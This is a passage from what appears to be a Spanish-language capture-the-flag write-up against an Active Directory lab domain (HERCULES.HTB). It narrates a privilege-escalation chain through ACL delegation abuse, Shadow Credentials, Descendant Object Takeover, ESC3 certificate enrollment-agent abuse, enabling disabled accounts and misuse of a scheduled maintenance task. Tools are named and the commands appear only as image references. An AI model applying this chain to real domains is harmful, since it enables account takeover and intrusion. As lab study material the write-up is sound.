Adicionalmente, las entradas examinadas presentaban los indicadores INHERITED_ACE y CONTAINER_INHERIT_ACE, cuya concurrencia aportaba información significativa sobre el origen y la propagación de las autorizaciones. El primero señalaba que la entrada había sido incorporada al descriptor de seguridad mediante un mecanismo de herencia, mientras que el segundo identificaba una configuración de propagación hacia objetos contenedores descendientes. Esta combinación permitía inferir que los permisos observados no habían sido necesariamente asignados de forma explícita sobre la identidad auditor, sino que procedían de una delegación establecida en un nivel superior de la jerarquía del directorio.

<img src="assets/43.png">

Con el propósito de determinar el origen de dicha delegación y evaluar su alcance efectivo, se amplió la inspección hacia la unidad organizativa Security Department, contenedor en el que se encontraba ubicado el objeto analizado. La revisión de su descriptor de seguridad permitió identificar autorizaciones concedidas al grupo Recruitment Managers que comprendían derechos de modificación asociados a WriteRDN y WriteCN, así como capacidades DeleteChild y CreateChild sobre el propio contenedor organizativo.

La identificación de estos derechos evidenciaba una delegación administrativa cuyo alcance trascendía la modificación de atributos nominales individuales. Mientras que las autorizaciones WriteRDN y WriteCN estaban relacionadas con determinadas operaciones de modificación de nombres, los derechos DeleteChild y CreateChild intervenían en el control de las operaciones de eliminación y creación de objetos subordinados dentro de una unidad organizativa. Su concurrencia constituía, por tanto, un indicio relevante de posibles capacidades de reorganización de objetos dentro de la estructura lógica del dominio.

<img src="assets/44.png">

Esta configuración adquiría especial interés por sus posibles implicaciones sobre las operaciones de traslado de objetos entre unidades organizativas. En Active Directory, la reubicación de un objeto dentro del mismo dominio puede modificar su posición jerárquica sin alterar necesariamente su identificador de seguridad (Security Identifier, SID), preservando así su identidad de seguridad mientras cambia el contenedor del que depende.

No obstante, la viabilidad de estas operaciones se encuentra condicionada por la combinación efectiva de permisos sobre el objeto afectado y los contenedores de origen y destino, así como por las restricciones de protección y autorización aplicables. En consecuencia, los derechos identificados sobre Security Department no permitían concluir, de manera aislada, que el grupo Recruitment Managers pudiera trasladar indiscriminadamente sus objetos hacia cualquier otra unidad organizativa del dominio.

La relevancia potencial de esta capacidad residía en las consecuencias que una modificación de la ubicación jerárquica podría introducir sobre el modelo de autorización. Los objetos de Active Directory pueden recibir entradas de control de acceso heredadas de sus contenedores superiores, de modo que su traslado a una unidad organizativa diferente puede modificar el conjunto de autorizaciones heredadas que les resultan aplicables. Este comportamiento introduce un escenario de especial sensibilidad cuando existen delegaciones administrativas heterogéneas entre departamentos, puesto que un cambio de ubicación podría alterar las capacidades de control ejercidas por determinados grupos sobre una misma identidad.

La correlación de los permisos identificados permitió establecer una hipótesis de investigación centrada en la posible interacción entre las capacidades de modificación nominal, las autorizaciones sobre objetos subordinados y los mecanismos de herencia de permisos. En particular, resultaba pertinente determinar si las delegaciones concedidas a Recruitment Managers permitían efectuar operaciones de reorganización sobre identidades del departamento de seguridad y, en caso afirmativo, evaluar cómo una eventual modificación de su ubicación podría repercutir sobre los derechos efectivos aplicables a dichos objetos.

<p align="center"><strong><u>WinRM Access</u></strong></p>

La identificación de permisos delegados sobre las unidades organizativas del dominio permitió formular una hipótesis de escalada de privilegios fundamentada en la interacción entre las capacidades de reubicación de objetos y los mecanismos de herencia de las listas de control de acceso de Active Directory. La materialización de esta posibilidad requería identificar un contenedor de destino en el que existieran autorizaciones previamente establecidas sobre los objetos subordinados, de manera que una eventual modificación de su ubicación jerárquica pudiera alterar las capacidades de control ejercidas sobre ellos.

En este contexto, la unidad organizativa Web Department adquirió especial relevancia. Las comprobaciones efectuadas previamente mediante BloodHound habían permitido determinar que la identidad natalie.a pertenecía al grupo Web Support, el cual disponía de derechos GenericWrite sobre determinados objetos de usuario ubicados en dicho contenedor. Esta configuración introducía una relación de interés entre las delegaciones administrativas del departamento web y las capacidades de reorganización de objetos identificadas durante el análisis de las ACL.

Con objeto de evaluar la viabilidad de esta hipótesis, se examinó el descriptor de seguridad de la unidad organizativa Web Department, prestando especial atención a las autorizaciones concedidas al grupo Recruitment Managers. Los resultados permitieron identificar derechos equivalentes a los observados previamente sobre Security Department, incluidos permisos relacionados con la modificación nominal y la administración de objetos subordinados. Esta correspondencia proporcionaba evidencias adicionales sobre la existencia de delegaciones administrativas compatibles con determinadas operaciones de reubicación entre ambos contenedores, aunque su ejecución efectiva continuaba condicionada por las autorizaciones aplicables a los objetos y a las unidades organizativas involucradas.

<img src="assets/45.png">

La siguiente fase del análisis se centró en determinar si alguna de las identidades accesibles desde el contexto de seguridad de natalie.a permitía alcanzar las capacidades delegadas al grupo Recruitment Managers. La revisión de las relaciones previamente recopiladas mediante BloodHound permitió recuperar un hallazgo significativo: el grupo Web Support disponía de permisos GenericWrite sobre el objeto de usuario bob.w, cuya pertenencia a Recruitment Managers había sido identificada durante la enumeración inicial.

Esta relación constituía un punto de convergencia entre dos ámbitos de autorización diferenciados. Por una parte, la identidad natalie.a heredaba determinadas capacidades de modificación sobre bob.w mediante su pertenencia a Web Support. Por otra, la cuenta bob.w pertenecía a un grupo con autorizaciones delegadas sobre las unidades organizativas previamente examinadas. En consecuencia, la posibilidad de comprometer el contexto de autenticación de esta última identidad representaba una vía potencial para acceder a capacidades administrativas que no se encontraban directamente disponibles para la cuenta inicialmente controlada.

El análisis de los permisos sobre bob.w permitió evaluar la viabilidad de una técnica de abuso de credenciales alternativas conocida como Shadow Credentials, fundamentada en la manipulación de información criptográfica asociada a la autenticación de identidades en Active Directory. Bajo determinadas condiciones de configuración y autorización, este mecanismo permite incorporar material de autenticación basado en claves públicas a un objeto de usuario y utilizarlo posteriormente para acreditar el control de dicha identidad mediante Kerberos.

<img src="assets/46.png">

Las comprobaciones realizadas permitieron materializar este escenario sobre la cuenta bob.w. La autenticación mediante el certificado asociado al material criptográfico incorporado proporcionó un ticket Kerberos válido para dicha identidad y permitió recuperar adicionalmente su hash NT. Este resultado confirmó que las capacidades de modificación disponibles sobre el objeto habían podido traducirse en el compromiso efectivo de su contexto de autenticación, ampliando el alcance de las operaciones disponibles más allá de los privilegios originalmente asociados a natalie.a.

<img src="assets/47.png">

Una vez obtenido el material de autenticación correspondiente a bob.w, se incorporó el ticket Kerberos al contexto operativo utilizado durante la evaluación y se estableció una nueva sesión de consulta mediante PowerView. La utilización de esta identidad permitió disponer de las autorizaciones derivadas de su pertenencia al grupo Recruitment Managers, habilitando la evaluación práctica de las operaciones de reorganización de objetos previamente identificadas en los descriptores de seguridad del dominio.

A partir de este nuevo contexto de autorización, se procedió a trasladar el objeto correspondiente a la cuenta auditor desde la unidad organizativa Security Department hacia Web Department. La operación permitió modificar su ubicación dentro de la jerarquía del directorio, situándolo bajo un contenedor en el que existían delegaciones de escritura asociadas al grupo Web Support.

<img src="assets/48.png">

La reubicación resultaba especialmente significativa por sus implicaciones sobre el modelo de autorización heredado. Al modificar el contenedor del que dependía el objeto auditor, se alteraba el contexto jerárquico utilizado para determinar las entradas de control de acceso heredables que podían resultar aplicables. En las condiciones observadas, esta modificación permitió situar la identidad dentro del ámbito de control de los permisos GenericWrite asociados al grupo Web Support, del que formaba parte natalie.a.

La secuencia evidenció una trayectoria de escalada de privilegios sustentada en relaciones de autorización indirectas. El control inicial sobre natalie.a proporcionó capacidades de modificación sobre bob.w; el compromiso de esta última identidad permitió acceder a las delegaciones administrativas de Recruitment Managers; y la utilización de dichas autorizaciones posibilitó reubicar auditor dentro de un contenedor sometido a permisos de escritura previamente accesibles. Finalmente, el aprovechamiento de estos permisos permitió comprometer el mecanismo de autenticación de la identidad reubicada.

<img src="assets/51.png">

Una vez obtenido un ticket Kerberos válido para auditor, la investigación se orientó hacia la evaluación de sus capacidades de acceso remoto. Durante la enumeración inicial se había identificado la exposición de Windows Remote Management mediante el puerto TCP/5986, asociado al transporte HTTPS. En consecuencia, se consideró la utilización de Evil-WinRM, herramienta compatible con la administración remota mediante WinRM, contemplando la necesidad de establecer una conexión autenticada mediante Kerberos sobre un canal protegido mediante TLS.

<img src="assets/50.png">

<p align="center"><strong><u>Lateral Movement</u></strong></p>

Tras la obtención de acceso autenticado mediante la identidad auditor, se procedió a efectuar una nueva recopilación de información sobre las relaciones de autorización existentes en Active Directory. Esta actividad tuvo como finalidad reevaluar la superficie de privilegios accesible desde el nuevo contexto de seguridad e identificar posibles trayectorias adicionales de compromiso que permitieran ampliar el control sobre la infraestructura, particularmente sobre los sistemas y las identidades vinculados al controlador de dominio.

<img src="assets/52.png">

Para ello, se realizó una nueva enumeración mediante RustHound, incorporando posteriormente los resultados al repositorio de análisis y registrando la identidad auditor como comprometida. Con objeto de evitar que las consultas priorizaran relaciones de acceso remoto previamente aprovechadas, se excluyeron de los criterios de búsqueda las conexiones representadas mediante CanPSRemote, orientando la exploración hacia delegaciones administrativas y relaciones de control todavía no examinadas.

<img src="assets/53.png">

El análisis permitió identificar una nueva trayectoria de interés, fundamentada en la pertenencia de auditor al grupo Forest Management. Según las relaciones recopiladas, dicho grupo disponía de derechos GenericAll sobre la unidad organizativa Forest Migration, dentro de la cual se encontraba el objeto de usuario IIS_Administrator. Esta configuración resultaba especialmente significativa, puesto que concedía a un grupo funcional capacidades de control de amplio alcance sobre un contenedor del directorio que albergaba identidades potencialmente sensibles.

De forma complementaria, la representación gráfica permitió identificar una relación AllowedToAct asociada a la cuenta de equipo IIS_Webserver$ y al controlador de dominio. Este hallazgo sugería la existencia de una configuración de delegación restringida basada en recursos (Resource-Based Constrained Delegation, RBCD), cuya relevancia debía evaluarse atendiendo a los permisos efectivos y a las condiciones de autenticación aplicables. Aunque dicha relación no constituía el objeto inmediato de las comprobaciones, se incorporó al conjunto de evidencias relevantes para el análisis posterior de las relaciones de confianza entre sistemas.

La identificación de derechos GenericAll sobre Forest Migration motivó una evaluación específica de las posibilidades de control sobre los objetos subordinados a dicha unidad organizativa. En Active Directory, las autorizaciones concedidas sobre un contenedor pueden permitir la modificación de su descriptor de seguridad y la definición de entradas de control de acceso susceptibles de propagarse hacia los objetos descendientes. Esta circunstancia constituye el fundamento de una técnica conocida como Descendant Object Takeover (DOT), mediante la cual una delegación excesivamente permisiva sobre una unidad organizativa puede extender capacidades de control hacia identidades y recursos contenidos en ella.

Con el propósito de comprobar el alcance efectivo de esta configuración, se utilizó bloodyAD para introducir una delegación de control total asociada al contexto de seguridad comprometido, aprovechando las capacidades administrativas previamente identificadas sobre Forest Migration. La modificación perseguía evaluar si las autorizaciones establecidas sobre el contenedor podían propagarse hacia sus objetos subordinados y proporcionar capacidades adicionales de modificación sobre las identidades comprendidas en su ámbito jerárquico.

<img src="assets/54.png">

Una vez incorporada la nueva autorización, se examinó la posibilidad de ejercer derechos GenericAll sobre la cuenta IIS_Administrator. La disponibilidad efectiva de dicho nivel de control habría permitido evaluar modificaciones sobre atributos sensibles del objeto, incluidos aquellos relacionados con mecanismos alternativos de autenticación. En particular, se consideró la utilización de Shadow Credentials, técnica previamente validada durante la investigación, como alternativa a la modificación directa de la contraseña de la cuenta.

<img src="assets/55.png">

Sin embargo, las comprobaciones efectuadas sobre IIS_Administrator fueron rechazadas mediante un error de insuficiencia de permisos. Este resultado evidenciaba que las capacidades de control establecidas sobre el contenedor no se estaban materializando sobre la identidad objetivo en las condiciones esperadas, circunstancia que justificó una evaluación diferencial para determinar si la restricción afectaba al mecanismo de delegación en su conjunto o exclusivamente al objeto examinado.

<img src="assets/56.png">

Con esta finalidad, se seleccionó una segunda identidad perteneciente a la misma unidad organizativa, identificada como james.s, sobre la que se reprodujeron las comprobaciones de modificación. A diferencia del comportamiento observado con IIS_Administrator, las operaciones realizadas sobre esta cuenta concluyeron satisfactoriamente, confirmando que la delegación introducida sobre Forest Migration podía proporcionar capacidades efectivas de control sobre determinados objetos descendientes. 

<img src="assets/57.png">

La divergencia entre ambos resultados permitió descartar, en las condiciones examinadas, un fallo generalizado del mecanismo de propagación de permisos y orientar el análisis hacia las particularidades del descriptor de seguridad de IIS_Administrator. La inspección de las propiedades de esta identidad mediante BloodHound reveló que el atributo adminCount presentaba el valor 1, circunstancia compatible con la aplicación actual o histórica de mecanismos especiales de protección destinados a determinadas cuentas privilegiadas de Active Directory.

<img src="assets/58.png">

Este hallazgo permitió formular una explicación técnica coherente con el comportamiento observado. Active Directory incorpora un mecanismo de protección de cuentas y grupos administrativos basado en el objeto AdminSDHolder, cuyo descriptor de seguridad sirve como referencia para preservar las autorizaciones de determinados principales privilegiados. Cuando una identidad se encuentra sometida a esta protección, su descriptor de seguridad puede mantenerse desvinculado de la herencia ordinaria procedente de los contenedores superiores, impidiendo que determinadas delegaciones administrativas establecidas sobre unidades organizativas afecten a sus permisos efectivos.

En este contexto, la ausencia de propagación de los derechos introducidos sobre Forest Migration hacia IIS_Administrator resultaba compatible con la existencia de restricciones de herencia asociadas a dicho mecanismo de protección. La diferencia observada respecto de james.s reforzaba esta interpretación, puesto que evidenciaba que las autorizaciones del contenedor podían aplicarse satisfactoriamente a otros objetos de la misma unidad organizativa.

No obstante, el valor adminCount=1 debía interpretarse como un indicador de especial relevancia y no como una demostración aislada de que la protección continuase activa. La confirmación definitiva requeriría examinar las propiedades de herencia del descriptor de seguridad de IIS_Administrator, así como su pertenencia efectiva a grupos administrativos protegidos.

<p align="center"><strong><u>Enumerate ADCS</u></strong></p>

Ante las restricciones identificadas durante la evaluación de las delegaciones administrativas sobre los objetos protegidos del directorio, se consideró pertinente ampliar el alcance de la investigación hacia otros componentes de la infraestructura susceptibles de introducir relaciones de confianza o mecanismos alternativos de autenticación. En este contexto, se identificó la presencia de Active Directory Certificate Services (AD CS), cuya integración con los servicios de dominio justificaba un análisis específico de las políticas de emisión de certificados, las plantillas disponibles y las autorizaciones delegadas a los distintos principales de seguridad.

Con este propósito, se recurrió a certipy-ad, herramienta especializada en la enumeración de configuraciones de AD CS y en la identificación de condiciones de seguridad potencialmente permisivas. Su utilización permitió orientar las comprobaciones hacia la caracterización de las plantillas de certificados publicadas y de los mecanismos de inscripción habilitados por la autoridad de certificación.

Los resultados de la enumeración no identificaron plantillas que satisficieran los criterios de vulnerabilidad evaluados por la herramienta. Sin embargo, el examen de la configuración de la autoridad de certificación permitió localizar una delegación de especial interés relacionada con el grupo Smartcard Operators y sus capacidades de inscripción de certificados en representación de terceros.

<img src="assets/59.png">

<p align="center"><strong><u>Compromising Smartcard Operators</u></strong></p>

La correlación de las autorizaciones identificadas durante la enumeración de Active Directory Certificate Services permitió reconocer una configuración compatible con el escenario de escalada de privilegios denominado ESC3, fundamentado en el aprovechamiento de certificados de agente de inscripción para solicitar credenciales digitales en representación de terceros. En particular, la pertenencia al grupo Smartcard Operators confería capacidades de inscripción sobre la plantilla EnrollmentAgent, mientras que las delegaciones adicionales observadas permitían intervenir en solicitudes de certificados destinadas a identidades comprendidas en el ámbito de Domain Employees.

La concurrencia de estas autorizaciones constituía una superficie de especial sensibilidad, puesto que podía facilitar la obtención de certificados asociados a identidades distintas de la solicitante, siempre que se satisficieran las condiciones de emisión, las restricciones de los agentes de inscripción y las políticas de autenticación aplicables.

La relevancia de este hallazgo motivó una nueva evaluación de las relaciones de autorización previamente recopiladas mediante BloodHound, orientada a identificar posibles trayectorias de acceso hacia el grupo Smartcard Operators. El análisis permitió reconocer una relación de control adicional que involucraba nuevamente a la unidad organizativa Forest Migration, cuya configuración de seguridad había sido examinada durante las fases precedentes. En esta ocasión, la trayectoria identificada conducía hacia la cuenta fernando.r, cuya posición dentro de la estructura de pertenencias del dominio la convertía en una identidad de interés para la progresión del análisis.

<img src="assets/60.png">

La identificación de esta cuenta adquirió especial relevancia al considerar las restricciones encontradas anteriormente sobre IIS_Administrator. Mientras que esta última identidad presentaba el atributo adminCount establecido en 1, circunstancia compatible con la aplicación actual o histórica de mecanismos especiales de protección administrativa, la inspección de fernando.r no reveló dicha condición. Esta diferencia justificaba examinar si su descriptor de seguridad admitía la propagación de las autorizaciones heredables establecidas sobre el contenedor organizativo superior.

Con este propósito, se reprodujo la modificación de las autorizaciones sobre Forest Migration, aprovechando los derechos GenericAll derivados de la pertenencia de auditor al grupo Forest Management. La operación permitió restablecer una delegación de control total susceptible de propagarse hacia los objetos descendientes que mantuvieran habilitada la herencia de permisos, proporcionando un contexto adecuado para comprobar las capacidades efectivas de modificación sobre fernando.r.

<img src="assets/61.png">

Durante las comprobaciones posteriores se identificó una restricción adicional relacionada con el estado administrativo de la cuenta. La identidad fernando.r se encontraba deshabilitada, circunstancia que impedía utilizarla directamente para establecer un contexto ordinario de autenticación. Esta condición resultaba coherente con el estado observado en los objetos examinados dentro de la unidad organizativa.

<img src="assets/62.png">

Una vez constatada la disponibilidad de los permisos necesarios sobre el objeto, se procedió a modificar su estado administrativo para habilitar la autenticación. Esta actuación permitió superar la restricción asociada a la deshabilitación de la cuenta y continuar con la evaluación del mecanismo de credenciales alternativas previamente utilizado durante la investigación.

Las comprobaciones posteriores mediante autenticación basada en certificados concluyeron satisfactoriamente, permitiendo obtener un Ticket Granting Ticket (TGT) de Kerberos correspondiente a fernando.r, junto con el hash NT asociado a dicha identidad. La obtención de ambos elementos confirmó que las capacidades de modificación alcanzadas mediante la delegación heredada habían permitido comprometer efectivamente el contexto de autenticación de la cuenta, trascendiendo la mera posibilidad de alterar atributos administrativos del objeto.

<img src="assets/63.png">

<p align="center"><strong><u>ESC3</u></strong></p>

Una vez obtenido un contexto de autenticación Kerberos válido correspondiente a la identidad fernando.r, se procedió a evaluar la viabilidad del mecanismo de inscripción delegada de certificados identificado durante la enumeración de Active Directory Certificate Services. La pertenencia de dicha cuenta al ámbito de autorización asociado a Smartcard Operators permitía examinar las capacidades de emisión de certificados mediante la plantilla EnrollmentAgent, cuya configuración había sido previamente relacionada con un posible escenario de escalada de privilegios ESC3.

<img src="assets/64.png">

Con el propósito de seleccionar una identidad cuya suplantación proporcionase capacidades adicionales de acceso a la infraestructura, se amplió la enumeración de los integrantes del grupo Domain Employees, conjunto sobre el que las delegaciones identificadas permitían efectuar determinadas solicitudes de certificados en representación de terceros. El análisis reveló un número considerable de identidades, entre las que destacó especialmente ashley.b, cuya relevancia había quedado establecida durante las fases anteriores de reconocimiento. 

<img src="assets/65.png">

La selección de esta cuenta respondió a la convergencia de evidencias previamente recopiladas. Por una parte, la enumeración de recursos compartidos mediante SMB había permitido identificar un acceso directo que referenciaba un script de PowerShell alojado en su directorio personal y vinculado documentalmente con procedimientos de restablecimiento de contraseñas.

Por otra, el análisis de relaciones de autorización mediante BloodHound había identificado una relación CanPSRemote asociada a dicha identidad, circunstancia compatible con la existencia de capacidades de administración remota mediante PowerShell. La combinación de ambos hallazgos convertía a ashley.b en un objetivo de especial interés para profundizar en los procedimientos administrativos internos y en las delegaciones de seguridad del dominio.

La evaluación del escenario ESC3 se inició mediante la solicitud de un certificado de agente de inscripción asociado a fernando.r, aprovechando las autorizaciones previamente identificadas sobre la plantilla EnrollmentAgent. La emisión satisfactoria del certificado permitió disponer de material criptográfico destinado a acreditar capacidades de inscripción delegada ante la autoridad de certificación, proporcionando el elemento necesario para evaluar solicitudes posteriores realizadas en representación de otras identidades.

<img src="assets/66.png">

A continuación, se examinó la compatibilidad de las plantillas publicadas con el mecanismo de inscripción en nombre de terceros. En este contexto, adquirió especial relevancia la plantilla predeterminada User, cuya configuración correspondía a una plantilla de esquema versión 1, identificada mediante el atributo msPKI-Template-Schema-Version. Esta característica resultaba pertinente debido a las diferencias existentes entre los requisitos de autorización y las políticas de firma aplicables a las distintas generaciones de plantillas de certificados.

La configuración observada permitió seleccionar User como plantilla destinataria para evaluar una solicitud de certificado asociada a ashley.b, utilizando el certificado de agente de inscripción previamente emitido para fernando.r como elemento de autorización. La operación perseguía comprobar si la autoridad de certificación aceptaba una solicitud delegada capaz de producir material criptográfico válido para la autenticación de la identidad seleccionada.

Las primeras comprobaciones no concluyeron satisfactoriamente, debido a la aparición de un error relacionado con el mecanismo de comunicación RPC utilizado durante la solicitud. Esta incidencia motivó una revisión de la documentación técnica y de las incidencias registradas en el repositorio de desarrollo de Certipy, donde se identificó una modificación destinada a resolver problemas de compatibilidad en determinados escenarios de inscripción delegada sometidos a restricciones específicas.

<img src="assets/67.png">

El análisis de dicha modificación permitió identificar la utilización de Distributed Component Object Model (DCOM) como alternativa de comunicación para determinadas solicitudes de inscripción. Tras adaptar el entorno de evaluación a la implementación correspondiente y utilizar el modificador -dcom, la operación concluyó satisfactoriamente, permitiendo obtener un certificado emitido para la identidad ashley.b.

<img src="assets/68.png">

La emisión del certificado constituyó una evidencia concluyente de que las autorizaciones de inscripción delegada podían materializarse en la obtención de credenciales digitales correspondientes a una identidad distinta de la solicitante. En consecuencia, el escenario inicialmente identificado como compatible con ESC3 quedó validado en las condiciones específicas de configuración observadas, demostrando que el control de una cuenta autorizada como agente de inscripción permitía comprometer el mecanismo de autenticación de otra identidad comprendida en el ámbito de delegación.

El certificado recuperado se encontraba encapsulado en un contenedor PKCS#12, con extensión .pfx, que incorporaba el material criptográfico necesario para su utilización. Con objeto de adecuarlo a los requisitos de autenticación del cliente de administración remota, se empleó OpenSSL para extraer el certificado y su correspondiente clave privada, obteniendo representaciones independientes compatibles con el procedimiento de conexión previsto.

<img src="assets/69.png">

Una vez preparados ambos componentes, se efectuó una comprobación de acceso mediante Windows Remote Management (WinRM), utilizando el certificado emitido para ashley.b como material de autenticación. La conexión se estableció satisfactoriamente, permitiendo obtener una sesión remota bajo dicha identidad y corroborando que el certificado recuperado no constituía únicamente un artefacto criptográfico válido, sino una credencial funcional aceptada por la infraestructura.

<img src="assets/70.png">

El establecimiento de esta sesión permitió retomar el análisis de los procedimientos administrativos internos identificados durante la enumeración inicial de recursos compartidos. La inspección del escritorio de ashley.b reveló referencias al mecanismo de mantenimiento de contraseñas previamente localizado en el recurso departamental de tecnologías de la información. En particular, se identificó una tarea programada denominada Password Cleanup, cuya denominación y referencias asociadas sugerían su vinculación con operaciones automatizadas de mantenimiento sobre objetos del directorio.

<img src="assets/71.png">

La investigación se amplió mediante el examen de la correspondencia almacenada en el directorio Mail, donde se recuperó una conversación relacionada con incidencias experimentadas durante los procedimientos de restablecimiento de contraseñas. En dicha comunicación, ashley.b trasladaba a los administradores del dominio las dificultades encontradas por el equipo de soporte al intentar restablecer la contraseña de la cuenta will.s, perteneciente al departamento de ingeniería, pese a disponer aparentemente de las autorizaciones administrativas necesarias para realizar dicha operación.

<img src="assets/72.png">

La naturaleza de esta incidencia presentaba una correspondencia significativa con las restricciones observadas anteriormente durante la evaluación de IIS_Administrator.

<img src="assets/73.png">

En ambos escenarios, determinadas capacidades administrativas aparentemente disponibles no podían ejercerse satisfactoriamente sobre objetos concretos del directorio, circunstancia compatible con la existencia de restricciones de herencia asociadas a mecanismos especiales de protección de identidades.

<img src="assets/74.png">

Con objeto de profundizar en el funcionamiento del procedimiento de mantenimiento, se continuó la inspección del perfil de usuario hasta identificar un directorio no convencional, ubicado en C:\Users\ashley.b\Scripts.

<img src="assets/75.png">

La revisión permitió localizar el código fuente utilizado por la tarea programada Password Cleanup, proporcionando acceso a la lógica responsable de las operaciones automatizadas de mantenimiento. El análisis estático del script reveló un comportamiento de especial relevancia: el procedimiento recorría los objetos de Active Directory subordinados al contenedor OU=DCHERCULES,DC=HERCULES,DC=HTB y evaluaba las autorizaciones asociadas al grupo IT Support sobre cada uno de ellos.

En particular, la lógica examinada contemplaba la identificación de objetos sobre los que dicho grupo dispusiera de derechos ExtendedRight o GenericAll. Cuando se satisfacían las condiciones establecidas, el procedimiento invocaba una función denominada CleanArtifacts, encargada de modificar determinados elementos del estado de protección del objeto.

El examen de esta función permitió determinar que las operaciones ejecutadas incluían la eliminación del valor asociado al atributo adminCount y la rehabilitación de la herencia de permisos desde el contenedor organizativo superior. Esta combinación resultaba especialmente significativa, puesto que podía restablecer la aplicabilidad de autorizaciones heredadas sobre identidades cuyo descriptor de seguridad hubiera mantenido previamente restringida dicha propagación.

La relevancia del hallazgo trascendía el propósito administrativo aparente del procedimiento. Aunque la tarea parecía concebida para corregir situaciones en las que determinadas cuentas conservaban restricciones de seguridad incompatibles con las delegaciones funcionales del equipo de soporte, su implementación introducía una interacción potencialmente peligrosa entre los permisos delegados y los mecanismos de protección de objetos sensibles.

En particular, la posibilidad de que un procedimiento automatizado modificase el estado de herencia de una identidad en función de las autorizaciones detectadas para IT Support planteaba un escenario en el que determinadas alteraciones de los permisos del directorio podrían desencadenar modificaciones adicionales sobre los descriptores de seguridad de los objetos afectados.

Esta circunstancia adquiría especial interés al considerar las restricciones previamente observadas sobre IIS_Administrator. La imposibilidad de materializar las autorizaciones heredables introducidas sobre Forest Migration había sido relacionada con las propiedades de protección de dicha identidad. El descubrimiento de un procedimiento capaz de modificar el atributo adminCount y rehabilitar la herencia de permisos proporcionaba, por tanto, una explicación funcional de cómo determinadas restricciones administrativas podían ser alteradas mediante procesos internos de mantenimiento.

<img src="assets/76.png">

<p align="center"><strong><u>Compromising IIS Administrator</u></strong></p>

El análisis del procedimiento automatizado Password Cleanup permitió identificar una interacción de especial trascendencia entre las delegaciones administrativas existentes en Active Directory y los mecanismos destinados a preservar la integridad de los descriptores de seguridad de las identidades protegidas. La lógica implementada por el script condicionaba determinadas operaciones de mantenimiento a la presencia de autorizaciones específicas concedidas al grupo IT Support, circunstancia que introducía una dependencia directa entre el estado de las listas de control de acceso del directorio y la modificación de propiedades sensibles de los objetos examinados.

Esta dependencia adquiría particular relevancia al considerar las capacidades previamente obtenidas mediante la identidad auditor, cuya pertenencia al grupo Forest Management proporcionaba derechos GenericAll sobre la unidad organizativa Forest Migration. Dichas autorizaciones conferían capacidad de modificación sobre la lista de control de acceso discrecional del contenedor, permitiendo alterar las delegaciones administrativas aplicables a su ámbito jerárquico.

La correlación de ambos hallazgos permitió identificar una debilidad en el modelo de confianza del procedimiento de mantenimiento. El script utilizaba como criterio de actuación la existencia de determinadas autorizaciones sobre los objetos del directorio, mientras que el contexto de seguridad comprometido disponía de capacidades suficientes para modificar las delegaciones que intervenían en dicha evaluación. En consecuencia, una alteración de los permisos concedidos a IT Support podía influir sobre el conjunto de objetos considerados elegibles para las operaciones automatizadas de limpieza.

Las comprobaciones efectuadas permitieron constatar que la configuración de autorizaciones sobre Forest Migration podía satisfacer las condiciones examinadas por el procedimiento de mantenimiento. En particular, la delegación de derechos GenericAll al grupo IT Support introducía una relación de control relevante sobre los objetos subordinados al contenedor, susceptible de ser interpretada por la lógica del script como una condición habilitante para la ejecución de las operaciones administrativas previstas.

<img src="assets/77.png">

Una vez establecida esta configuración, se recurrió al contexto de acceso remoto previamente obtenido mediante la identidad ashley.b para ejecutar la tarea programada Password Cleanup, sin depender de su siguiente activación ordinaria. Esta actuación permitió evaluar directamente el comportamiento del procedimiento frente a las autorizaciones presentes en el directorio y determinar sus efectos sobre los objetos comprendidos en el ámbito de análisis.

<img src="assets/78.png">

La ejecución del procedimiento produjo modificaciones sobre las propiedades de seguridad de los objetos que satisfacían las condiciones establecidas por el script. Entre las identidades afectadas se encontraba IIS_Administrator, cuyo atributo adminCount fue eliminado como parte de las operaciones de mantenimiento. Este resultado adquiría especial relevancia debido a que dicha cuenta había presentado anteriormente restricciones incompatibles con la propagación de las autorizaciones heredables establecidas sobre Forest Migration.

Con objeto de determinar si las restricciones previamente observadas habían dejado de impedir la aplicación de las delegaciones administrativas, se retomó el contexto de seguridad de auditor y se restablecieron las autorizaciones GenericAll asociadas a dicha identidad sobre Forest Migration. Esta operación permitió evaluar nuevamente la propagación de permisos hacia los objetos subordinados, especialmente sobre aquellos que anteriormente habían presentado comportamientos diferenciados debido a sus propiedades de protección. 

<img src="assets/79.png">

Las comprobaciones posteriores sobre IIS_Administrator proporcionaron un resultado sustancialmente distinto del obtenido durante la primera evaluación. En esta ocasión, las capacidades de modificación disponibles permitieron intervenir satisfactoriamente sobre los atributos relacionados con las credenciales alternativas de la cuenta, posibilitando la incorporación de material criptográfico asociado al mecanismo conocido como Shadow Credentials.

<img src="assets/80.png">

El éxito de esta operación constituyó una evidencia significativa de que las restricciones de autorización que anteriormente impedían modificar el objeto habían dejado de obstaculizar el procedimiento examinado. La diferencia entre ambos resultados permitió establecer una relación causal técnicamente consistente entre las modificaciones introducidas por la tarea de mantenimiento, la aplicabilidad posterior de las autorizaciones delegadas y la adquisición de capacidades efectivas de modificación sobre IIS_Administrator.

Durante la evaluación del nuevo contexto de autenticación se constató, asimismo, que la cuenta permanecía administrativamente deshabilitada. Esta condición constituía una restricción independiente de los permisos sobre su descriptor de seguridad, por lo que fue necesario modificar su estado antes de comprobar la validez del material criptográfico incorporado. La operación se efectuó desde el contexto de seguridad de auditor, aprovechando las capacidades de administración disponibles sobre el objeto.

Una vez habilitada la identidad, se procedió a verificar el funcionamiento del mecanismo de autenticación mediante certificados. La solicitud correspondiente concluyó satisfactoriamente, permitiendo obtener un Ticket Granting Ticket (TGT) de Kerberos asociado a IIS_Administrator. Este resultado confirmó que la cadena de modificaciones había permitido trascender las restricciones inicialmente identificadas y alcanzar un contexto de autenticación válido para una identidad cuyo compromiso había resultado inviable durante las comprobaciones anteriores.

La secuencia descrita evidenció una debilidad de especial trascendencia en la interacción entre los mecanismos de delegación administrativa y los procedimientos automatizados de mantenimiento del directorio. El control sobre las autorizaciones de una unidad organizativa permitió influir en las condiciones evaluadas por una tarea administrativa, cuyo funcionamiento modificó posteriormente propiedades de seguridad de una identidad sensible. La alteración resultante posibilitó ejercer derechos de modificación previamente ineficaces y culminó con la obtención de material de autenticación válido para la cuenta afectada.

<img src="assets/81.png">

<p align="center"><strong><u>Privilege Escalation</u></strong></p>

